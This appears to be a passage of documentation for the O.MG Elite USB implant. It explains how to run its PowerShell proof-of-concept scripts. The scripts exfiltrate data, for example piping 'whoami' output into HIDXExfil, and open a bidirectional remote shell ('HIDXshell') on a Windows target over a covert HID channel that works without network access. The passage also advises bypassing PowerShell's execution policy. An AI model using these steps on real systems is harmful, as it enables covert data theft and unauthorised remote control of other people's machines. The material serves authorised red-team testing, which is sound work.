## Windows: Covert Exfiltration ###
After deploying the O.MG Elite device on the  Windows target, Covert Exfiltration is as easy as executing the Proof of Concept, which can be downloaded here: [`win-hidexfil.ps1`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidexfil.ps1)

After importing the PoC, `import-module .\win-exfil.ps1`, data can then be exfiltrated by executing the function and defining the desired output. A few examples are listed below, for further instructions, refer to the PoCs description.

- `whoami | HIDXExfil` (Piping the output of the command "whoami" into the function, to exfiltrate its content)
- `HIDXExfil -VendorID D3C0 -ProductID D34D -Message "Hello World"` (Exfiltrating the string "Hello World", while defining a specific O.MG device)


## Windows: Covert Proxy ###
A bidirectional, powershell like connection can be achieved using the [`win-hidshell.ps1 PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidshell.ps1) in combination with our [`Universal Python listener`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxcli.py).

After the correct [`configuration of HIDX settings and the setup of the listener`](https://github.com/O-MG/O.MG-Firmware/wiki/Elite-Early-Access#configure-hidx-for-proxy), the Proof of Concept needs to be imported via Powershell: `import-module .\win-hidshell.ps1`

#### Identifying the endpoint ####

After importing the Powershell PoC, the script can be used simply by executing the function `HIDXshell`.
When plugging in your OMG Device you must identify the HID Endpoint to use. Setting a specific VID/PID can help with this identification. 

The device can be defined via the `VendorID` and `ProductID` parameters: `HIDXshell -VendorID D3C0 -ProductID D34D`. When not defined, the PoC uses the default values of the OMG device (D3C0&D3C0).
The system should now be ready to receive commands.

_You may need to allow the execution of scripts via the Execution Policy. The easiest way is to start powershell with the parameter `-executionpolicy bypass`_

![HIDXshell powershell](https://imgur.com/bdykYWh.png)

#### Remote Shell in Action ####

If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

![Py execution](https://imgur.com/G6EN61d.png)

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._